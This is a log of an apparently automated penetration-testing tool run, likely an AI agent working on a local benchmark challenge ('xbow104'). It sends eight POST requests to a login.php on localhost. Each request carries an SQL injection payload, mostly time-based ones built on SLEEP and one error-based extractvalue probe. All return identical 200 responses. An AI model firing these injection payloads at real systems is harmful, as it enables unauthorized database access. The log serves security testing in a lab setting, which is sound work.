[info] [8/8] http://127.0.0.1:33085/login.php -> status=200, body=1135 bytes, duration=4ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/temp/http-results-3927186427.txt
[info] === Batch Request Summary ===
Total: 8, Sent: 8, Responses: 8, Filtered: 0, Transport errors: 0
Status distribution: map[200:8]

--- Request #1 ---
URL: http://127.0.0.1:33085/login.php
Path: /login.php
HTTPS: false
Status: 200
Size: 1135 bytes
Duration: 6ms
request #1 packet (preview):
POST /login.php HTTP/1.1
Host: 127.0.0.1:33085
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 25

password=x&username=admin
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/temp/http-response-2516848356.txt
Response (truncated):
HTTP/1.1 200 OK
Server: nginx/1.18.0
Date: Sun, 06 Dec 2026 08:31:24 GMT
Content-Type: text/html; charset=UTF-8
Conn

--- Request #2 ---
URL: http://127.0.0.1:33085/login.php
Path: /login.php
HTTPS: false
Status: 200
Size: 1135 bytes
Duration: 5ms
request #2 packet (preview):
POST /login.php HTTP/1.1
Host: 127.0.0.1:33085
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 49

password=x&username=admin%27+AND+SLEEP%285%29--+-
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/temp/http-response-1972583629.txt
Response (truncated):
HTTP/1.1 200 OK
Server: nginx/1.18.0
Date: Sun, 06 Dec 2026 08:31:24 GMT
Content-Type: text/html; charset=UTF-8
Conn

--- Request #3 ---
URL: http://127.0.0.1:33085/login.php
Path: /login.php
HTTPS: false
Status: 200
Size: 1135 bytes
Duration: 6ms
request #3 packet (preview):
POST /login.php HTTP/1.1
Host: 127.0.0.1:33085
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 43

password=x&username=%27+OR+SLEEP%285%29--+-
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/temp/http-response-2698123737.txt
Response (truncated):
HTTP/1.1 200 OK
Server: nginx/1.18.0
Date: Sun, 06 Dec 2026 08:31:24 GMT
Content-Type: text/html; charset=UTF-8
Conn

--- Request #4 ---
URL: http://127.0.0.1:33085/login.php
Path: /login.php
HTTPS: false
Status: 200
Size: 1135 bytes
Duration: 5ms
request #4 packet (preview):
POST /login.php HTTP/1.1
Host: 127.0.0.1:33085
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 63

password=x&username=%27+OR+IF%281%3D1%2CSLEEP%285%29%2C0%29--+-
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/temp/http-response-1799501488.txt
Response (truncated):
HTTP/1.1 200 OK
Server: nginx/1.18.0
Date: Sun, 06 Dec 2026 08:31:24 GMT
Content-Type: text/html; charset=UTF-8
Conn

--- Request #5 ---
URL: http://127.0.0.1:33085/login.php
Path: /login.php
HTTPS: false
Status: 200
Size: 1135 bytes
Duration: 3ms
request #5 packet (preview):
POST /login.php HTTP/1.1
Host: 127.0.0.1:33085
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 54

password=SLEEP%285%29&username=%27+OR+SLEEP%285%29--+-
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/temp/http-response-3827250125.txt
Response (truncated):
HTTP/1.1 200 OK
Server: nginx/1.18.0
Date: Sun, 06 Dec 2026 08:31:24 GMT
Content-Type: text/html; charset=UTF-8
Conn

--- Request #6 ---
URL: http://127.0.0.1:33085/login.php
Path: /login.php
HTTPS: false
Status: 200
Size: 1135 bytes
Duration: 3ms
request #6 packet (preview):
POST /login.php HTTP/1.1
Host: 127.0.0.1:33085
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 91

password=x&username=admin%27+AND+extractvalue%281%2Cconcat%280x7e%2Cversion%28%29%29%29--+-
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/temp/http-response-1611975527.txt
Response (truncated):
HTTP/1.1 200 OK
Server: nginx/1.18.0
Date: Sun, 06 Dec 2026 08:31:24 GMT
Content-Type: text/html; charset=UTF-8
Conn

--- Request #7 ---
URL: http://127.0.0.1:33085/login.php
Path: /login.php
HTTPS: false
Status: 200
Size: 1135 bytes
Duration: 4ms
request #7 packet (preview):
POST /login.php HTTP/1.1
Host: 127.0.0.1:33085
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 83

password=x&username=admin%27+AND+%28SELECT+1+FROM+%28SELECT+SLEEP%285%29%29a%29--+-
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/temp/http-response-2257913122.txt
Response (truncated):
HTTP/1.1 200 OK
Server: nginx/1.18.0
Date: Sun, 06 Dec 2026 08:31:24 GMT
Content-Type: text/html; charset=UTF-8
Conn

--- Request #8 ---
URL: http://127.0.0.1:33085/login.php
Path: /login.php
HTTPS: false
Status: 200
Size: 1135 bytes
Duration: 4ms
request #8 packet (preview):
POST /login.php HTTP/1.1
Host: 127.0.0.1:33085
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 49

password=x&username=admin%22+AND+SLEEP%285%29--+-
Full response: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/temp/http-response-1830215898.txt
Response (truncated):
HTTP/1.1 200 OK
Server: nginx/1.18.0
Date: Sun, 06 Dec 2026 08:31:24 GMT
Content-Type: text/html; charset=UTF-8
Conn

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /login.php | 200 | 1135 | 6ms | 
2 | /login.php | 200 | 1135 | 5ms | 
3 | /login.php | 200 | 1135 | 6ms | 
4 | /login.php | 200 | 1135 | 5ms | 
5 | /login.php | 200 | 1135 | 3ms | 
6 | /login.php | 200 | 1135 | 3ms | 
7 | /login.php | 200 | 1135 | 4ms | 
8 | /login.php | 200 | 1135 | 4ms | 

[info] multi-packet summary: requests=8, sent=8, responses=8, filtered=0, errors=0, status=map[200:8]


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/aispace/1_session_20261206_2882f/task_plan-taskb1eba53d-b076-4aa3-8087-f4750a36edea_漏洞分类测试与对照实验/tool_calls/1_do_http_request_sqli_time_login/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/aispace/1_session_20261206_2882f/task_plan-taskb1eba53d-b076-4aa3-8087-f4750a36edea_漏洞分类测试与对照实验/tool_calls/1_do_http_request_sqli_time_login/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/aispace/1_session_20261206_2882f/task_plan-taskb1eba53d-b076-4aa3-8087-f4750a36edea_漏洞分类测试与对照实验/tool_calls/1_do_http_request_sqli_time_login/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/aispace/1_session_20261206_2882f/task_plan-taskb1eba53d-b076-4aa3-8087-f4750a36edea_漏洞分类测试与对照实验/tool_calls/1_do_http_request_sqli_time_login/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/aispace/1_session_20261206_2882f/task_plan-taskb1eba53d-b076-4aa3-8087-f4750a36edea_漏洞分类测试与对照实验/tool_calls/1_do_http_request_sqli_time_login/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/aispace/1_session_20261206_2882f/task_plan-taskb1eba53d-b076-4aa3-8087-f4750a36edea_漏洞分类测试与对照实验/tool_calls/1_do_http_request_sqli_time_login/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261206-162738_pid1495238/aispace/1_session_20261206_2882f/task_plan-taskb1eba53d-b076-4aa3-8087-f4750a36edea_漏洞分类测试与对照实验/tool_calls/1_do_http_request_sqli_time_login/manifest.json)
